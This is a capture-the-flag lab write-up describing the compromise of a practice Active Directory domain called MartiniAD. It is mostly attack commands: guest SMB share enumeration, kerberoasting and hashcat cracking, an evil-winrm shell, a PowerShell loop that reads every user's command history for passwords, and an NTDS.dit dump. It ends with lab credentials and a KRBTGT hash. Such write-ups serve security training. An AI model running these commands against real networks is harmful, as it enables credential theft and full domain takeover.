# Lab Report - MartiniAD


# Overview 
---
- **Difficulty**: Easy
- **Platform**: Windows - Active Directory
- **Link**: https://www.hacksmarter.org/courses/8da0b008-7692-4c3f-a861-b7a02a536e7b

## Resolution Summary 
---
After gaining a domain user's credentials in an SMB share using `guest` access, we discovered a kerberoastable account, which we abused to recover its cleartext password. Using this new access, we gained a WinRM shell session then we found administrator's credentials in the PowerShell commands' history, leading to domain compromise and NTDS.dit dumping.

# Information Gathering 
---
- Starting without credentials, we began by enumerating SMB shares using Guest access. We noticed that we had full access to a custom share called `notes`: 
```bash
nxc smb 10.1.250.140 -u 'guest' -p '' --shares
```
<p align="center">
  <img src="./assets/Screenshots/1.png" />
</p>


- Upon connecting to the `notes` share, we found a single file in there, which we downloaded to our machine: 
```bash
smbclient //10.1.250.140/notes -U 'fake' -N
get notes.txt
exit
```
<p align="center">
  <img src="./assets/Screenshots/2.png" />
</p>


- The `notes.txt` file contained credentials for the `mprice` user:
```bash
cat notes.txt
```
<p align="center">
  <img src="./assets/Screenshots/3.png" />
</p>


- Side Note: We couldn't gather bloodhound data using our credentialed access, likely because LDAP signing was enforced (requiring us to use LDAPS) but in the same time certificates were not set up on the DC, hence the error we got: 
```bash
nxc ldap 10.1.250.140 -u 'mprice' -p '*martini*' --bloodhound --collection all --dns-server 10.1.250.140
```
<p align="center">
  <img src="./assets/Screenshots/side1.png" />
</p>


- We enumerated Kerberoastable users and successfully retrieved the TGS for the `athena_svc` user: 
```bash
nxc ldap 10.1.250.140 -u 'mprice' -p '*martini*' --kerberoasting krb.txt --dns-server 10.1.250.140
```
<p align="center">
  <img src="./assets/Screenshots/4.png" />
</p>


- Afterwards, we cracked the hash and retrieved the cleartext password of the `athena_svc` user: 
```bash
hashcat -m 13100 athena_krb.txt ~/Downloads/rockyou.txt
```
<p align="center">
  <img src="./assets/Screenshots/5.png" />
</p>


- Following that, we discovered that the `athena_svc` user could gain a WinRM session on the target: 
```bash
nxc winrm 10.1.250.140 -u ATHENA_SVC -p '1dirtymartini'
```
<p align="center">
  <img src="./assets/Screenshots/6.png" />
</p>


- Knowing that, we gained a WinRM shell session as `athena_svc`:
```bash
evil-winrm -i 10.1.250.140 -u athena_svc -p '1dirtymartini'
whoami
```
<p align="center">
  <img src="./assets/Screenshots/7.png" />
</p>


- Once we had secured a shell session, we inspected the PowerShell commands history and found the administrator's credentials: 
```powershell
foreach($user in ((ls C:\users).fullname)){cat "$user\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt" -ErrorAction SilentlyContinue}
```
<p align="center">
  <img src="./assets/Screenshots/8.png" />
</p>


- Finally, using the administrator's credentials, we dumped NTDS.dit and obtained the hash of the `KRBTGT` account:
```bash
nxc smb 10.1.250.140 -u administrator -p 'ebz0yxy3txh9BDE*yeh' --ntds
```
<p align="center">
  <img src="./assets/Screenshots/9.png" />
</p>


# Trophy 
---
**KRBTGT NT hash → `22ebc290e67668629c8d0812662a9c51`**
